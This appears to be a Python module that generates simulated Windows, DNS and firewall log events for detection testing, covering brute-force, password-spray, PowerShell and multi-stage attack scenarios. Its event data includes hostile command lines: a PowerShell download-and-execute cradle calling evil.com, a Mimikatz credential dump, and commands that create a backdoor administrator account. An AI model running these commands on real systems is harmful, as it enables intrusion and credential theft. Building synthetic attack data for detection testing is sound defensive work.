"""Synthetic event scenario definitions."""

import random
import uuid
from datetime import datetime, timedelta, timezone
from typing import Any

HOSTS = [
    "SRV-DC01", "SRV-DC02", "SRV-EXCH01", "SRV-WEB01",
    "SRV-DB01", "SRV-FILE01", "WS-USER-001", "WS-USER-002",
    "WS-USER-003", "WS-USER-004", "WS-USER-005", "WS-ADMIN-001",
]

USERS = [
    "jdoe", "asmith", "bwilson", "kjohnson", "mlee",
    "tanderson", "scooper", "rthompson", "lwhite", "dmartin",
    "admin-svc", "backup-svc", "monitor-svc",
]

DOMAINS = ["sentinelx.local", "corp.sentinelx.io"]

WINDOWS_EVENT_IDS = [4624, 4625, 4688, 1102, 4648, 4672, 4720, 4728, 4732, 4776]
PROCESSES = [
    "powershell.exe", "cmd.exe", "explorer.exe", "chrome.exe",
    "svchost.exe", "notepad.exe", "wmiprvse.exe", "mshta.exe",
    "regsvr32.exe", "rundll32.exe",
]

COMMAND_LINES = {
    "powershell.exe": [
        "powershell -EncodedCommand SGVsbG8gV29ybGQ=",
        "powershell Get-Process",
        "powershell -Command \"Invoke-Expression (New-Object Net.WebClient).DownloadString('http://evil.com/payload.ps1')\"",
        "powershell Get-WmiObject Win32_ComputerSystem",
        "powershell Invoke-Mimikatz -DumpCreds",
    ],
    "cmd.exe": [
        "cmd /c dir C:\\Users",
        "cmd /c whoami",
        "cmd /c ipconfig /all",
        "cmd /c net user jdoe /domain",
        "cmd /c net localgroup administrators",
    ],
    "explorer.exe": [
        "C:\\Windows\\Explorer.EXE",
    ],
}

IP_RANGES = [
    ("10.0.0.", 50, 200),
    ("10.0.1.", 50, 200),
    ("10.0.2.", 1, 50),
    ("192.168.1.", 100, 254),
]

EXTERNAL_IPS = [
    "45.33.32.156", "185.220.101.42", "91.121.89.115",
    "51.75.144.145", "194.26.29.122", "103.245.38.123",
    "198.51.100.1", "203.0.113.5",
]

URLS = [
    "https://example.com/login",
    "https://evil.com/payload.dll",
    "https://pastebin.com/raw/abc123",
    "https://docs.google.com/document/d/...",
    "https://sentinelx.io/api/events",
    "https://attacker.com/stolen-data",
]

DOMAINS_LIST = [
    "google.com", "microsoft.com", "sentinelx.io",
    "evil.com", "malware.net", "pastebin.com", "attacker.com",
]


def _random_ip(internal: bool = True) -> str:
    if internal:
        prefix, start, end = random.choice(IP_RANGES)
        return f"{prefix}{random.randint(start, end)}"
    return random.choice(EXTERNAL_IPS)


def _random_timestamp(base: datetime | None = None, max_days_ago: int = 7) -> datetime:
    base = base or datetime.now(timezone.utc)
    return base - timedelta(
        days=random.randint(0, max_days_ago),
        hours=random.randint(0, 23),
        minutes=random.randint(0, 59),
        seconds=random.randint(0, 59),
    )


def generate_normal_events(count: int = 50) -> list[dict[str, Any]]:
    """Generate normal benign activity events."""
    events = []
    for _ in range(count):
        ts = _random_timestamp()
        host = random.choice(HOSTS)
        event_type = random.choice(["AUTHENTICATION", "PROCESS_CREATION", "DNS_QUERY", "NETWORK_CONNECTION"])
        if event_type == "AUTHENTICATION":
            events.append({
                "source": "Windows",
                "EventID": 4624,
                "Timestamp": ts.isoformat(),
                "Computer": host,
                "TargetUserName": random.choice(USERS),
                "TargetDomainName": random.choice(DOMAINS),
                "IpAddress": _random_ip(),
                "simulated": True,
            })
        elif event_type == "PROCESS_CREATION":
            proc = random.choice(PROCESSES)
            events.append({
                "source": "Windows",
                "EventID": 4688,
                "Timestamp": ts.isoformat(),
                "Computer": host,
                "SubjectUserName": random.choice(USERS),
                "NewProcessName": proc,
                "CommandLine": random.choice(COMMAND_LINES.get(proc, ["unknown"])),
                "ParentProcessName": random.choice(PROCESSES),
                "simulated": True,
            })
        elif event_type == "DNS_QUERY":
            events.append({
                "source": "DNS",
                "Timestamp": ts.isoformat(),
                "hostname": host,
                "source_ip": _random_ip(),
                "query": random.choice(DOMAINS_LIST),
                "resolved_ip": _random_ip(False),
                "status": "success",
                "simulated": True,
            })
        else:
            events.append({
                "source": "Firewall",
                "Timestamp": ts.isoformat(),
                "hostname": host,
                "source_ip": _random_ip(),
                "destination_ip": _random_ip(False),
                "source_port": random.randint(1024, 65535),
                "destination_port": random.choice([22, 80, 443, 3389, 445, 1433]),
                "action": random.choice(["allow", "block"]),
                "status": random.choice(["allowed", "denied"]),
                "severity": "info",
                "simulated": True,
            })
    return events


def generate_brute_force_events(base_count: int = 50) -> list[dict[str, Any]]:
    """Generate brute force attack events."""
    events = []
    attacker_ip = _random_ip(False)
    target_host = random.choice(HOSTS)
    target_user = random.choice(USERS)
    base_time = datetime.now(timezone.utc)

    for i in range(base_count):
        ts = base_time - timedelta(minutes=base_count - i)
        success = i == base_count - 1
        events.append({
            "source": "Windows",
            "EventID": 4625 if not success else 4624,
            "Timestamp": ts.isoformat(),
            "Computer": target_host,
            "TargetUserName": target_user,
            "TargetDomainName": random.choice(DOMAINS),
            "IpAddress": attacker_ip,
            "simulated": True,
        })

    if base_count > 0:
        ts = base_time
        events.append({
            "source": "Windows",
            "EventID": 4688,
            "Timestamp": ts.isoformat(),
            "Computer": target_host,
            "SubjectUserName": target_user,
            "NewProcessName": "powershell.exe",
            "CommandLine": "powershell -Command \"Invoke-Expression (New-Object Net.WebClient).DownloadString('http://evil.com/payload.ps1')\"",
            "ParentProcessName": "cmd.exe",
            "simulated": True,
        })

    return events


def generate_password_spray_events(base_count: int = 30) -> list[dict[str, Any]]:
    """Generate password spraying attack events."""
    events = []
    attacker_ip = _random_ip(False)
    target_host = random.choice(HOSTS)
    target_users = random.sample(USERS, min(len(USERS), 8))
    base_time = datetime.now(timezone.utc)

    for i, user in enumerate(target_users):
        for attempt in range(3):
            ts = base_time - timedelta(minutes=len(target_users) * 3 - i * 3 - attempt)
            events.append({
                "source": "Windows",
                "EventID": 4625,
                "Timestamp": ts.isoformat(),
                "Computer": target_host,
                "TargetUserName": user,
                "TargetDomainName": random.choice(DOMAINS),
                "IpAddress": attacker_ip,
                "simulated": True,
            })

    for i, user in enumerate(target_users[:2]):
        ts = base_time - timedelta(minutes=i)
        events.append({
            "source": "Windows",
            "EventID": 4624,
            "Timestamp": ts.isoformat(),
            "Computer": target_host,
            "TargetUserName": user,
            "TargetDomainName": random.choice(DOMAINS),
            "IpAddress": attacker_ip,
            "simulated": True,
        })

    return events


def generate_powershell_events(base_count: int = 20) -> list[dict[str, Any]]:
    """Generate suspicious PowerShell execution events."""
    events = []
    host = random.choice(HOSTS)
    user = random.choice(USERS)
    base_time = datetime.now(timezone.utc)

    for i in range(base_count):
        ts = base_time - timedelta(minutes=base_count - i)
        encoded = i % 3 == 0
        cmd = random.choice(COMMAND_LINES["powershell.exe"]) if encoded else "powershell Get-Process"
        events.append({
            "source": "Windows",
            "EventID": 4688,
            "Timestamp": ts.isoformat(),
            "Computer": host,
            "SubjectUserName": user,
            "NewProcessName": "powershell.exe",
            "CommandLine": cmd,
            "ParentProcessName": random.choice(["cmd.exe", "explorer.exe"]),
            "simulated": True,
        })

    for i in range(3):
        ts = base_time - timedelta(minutes=i)
        events.append({
            "source": "Windows",
            "EventID": 4625,
            "Timestamp": ts.isoformat(),
            "Computer": host,
            "TargetUserName": "administrator",
            "TargetDomainName": random.choice(DOMAINS),
            "IpAddress": _random_ip(),
            "simulated": True,
        })

    return events


def generate_multi_stage_events(base_count: int = 100) -> list[dict[str, Any]]:
    """Generate a multi-stage attack chain."""
    events = []
    attacker_ip = _random_ip(False)
    target_host = random.choice([h for h in HOSTS if h.startswith("SRV-")])
    target_user = "jdoe"
    base_time = datetime.now(timezone.utc)

    for i in range(20):
        ts = base_time - timedelta(minutes=40 - i * 2)
        events.append({
            "source": "Windows",
            "EventID": 4625,
            "Timestamp": ts.isoformat(),
            "Computer": target_host,
            "TargetUserName": target_user,
            "TargetDomainName": random.choice(DOMAINS),
            "IpAddress": attacker_ip,
            "simulated": True,
        })

    ts = base_time - timedelta(minutes=2)
    events.append({
        "source": "Windows",
        "EventID": 4624,
        "Timestamp": ts.isoformat(),
        "Computer": target_host,
        "TargetUserName": target_user,
        "TargetDomainName": random.choice(DOMAINS),
        "IpAddress": attacker_ip,
        "simulated": True,
    })

    for i, cmd in enumerate([
        "powershell -Command \"Invoke-Expression (New-Object Net.WebClient).DownloadString('http://evil.com/ps1')\"",
        "powershell -EncodedCommand SQBuAHYAbwBrAGUALQBNAGkAbQBpAGsAYQB0AHoA",
        "cmd /c net user attacker Password123! /add",
        "cmd /c net localgroup administrators attacker /add",
        "powershell Get-WmiObject Win32_ComputerSystem",
    ]):
        ts = base_time - timedelta(minutes=10 - i * 2)
        events.append({
            "source": "Windows",
            "EventID": 4688,
            "Timestamp": ts.isoformat(),
            "Computer": target_host,
            "SubjectUserName": target_user,
            "NewProcessName": "powershell.exe" if "powershell" in cmd else "cmd.exe",
            "CommandLine": cmd,
            "ParentProcessName": "cmd.exe",
            "simulated": True,
        })

    for i in range(5):
        ts = base_time - timedelta(minutes=5 - i)
        events.append({
            "source": "Firewall",
            "Timestamp": ts.isoformat(),
            "hostname": target_host,
            "source_ip": _random_ip(),
            "destination_ip": attacker_ip,
            "source_port": random.randint(1024, 65535),
            "destination_port": random.choice([443, 8080, 8443]),
            "action": "allow",
            "status": "allowed",
            "severity": "medium",
            "simulated": True,
        })

    ts = base_time
    events.append({
        "source": "Windows",
        "EventID": 1102,
        "Timestamp": ts.isoformat(),
        "Computer": target_host,
        "SubjectUserName": target_user,
        "simulated": True,
    })

    return events


def get_scenario(name: str, count: int = 50) -> list[dict[str, Any]]:
    scenarios = {
        "normal": generate_normal_events,
        "brute-force": generate_brute_force_events,
        "password-spray": generate_password_spray_events,
        "powershell": generate_powershell_events,
        "multi-stage": generate_multi_stage_events,
    }
    generator = scenarios.get(name, generate_normal_events)
    return generator(count)
